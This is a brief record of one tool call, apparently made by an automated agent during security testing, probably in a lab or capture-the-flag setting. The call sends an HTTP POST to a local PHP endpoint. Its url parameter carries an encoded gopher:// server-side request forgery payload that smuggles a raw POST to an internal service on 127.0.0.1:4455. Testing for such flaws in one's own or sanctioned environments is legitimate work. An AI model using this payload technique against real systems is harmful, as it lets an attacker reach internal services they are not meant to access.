# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test gopher protocol to send raw POST data to /sku_process","directly_call_identifier":"ssrf_gopher_sku_process","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=gopher%3A%2F%2F127.0.0.1%3A4455%2F_POST%2520%2Fsku_process%2520HTTP%2F1.1%250AHost%3A%20127.0.0.1%3A4455%250AContent-Type%3A%20application%2Fx-www-form-urlencoded%250AContent-Length%3A%2037%250A%250Asku%3Dtest123%26name%3Dtest%26description%3Dtest","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

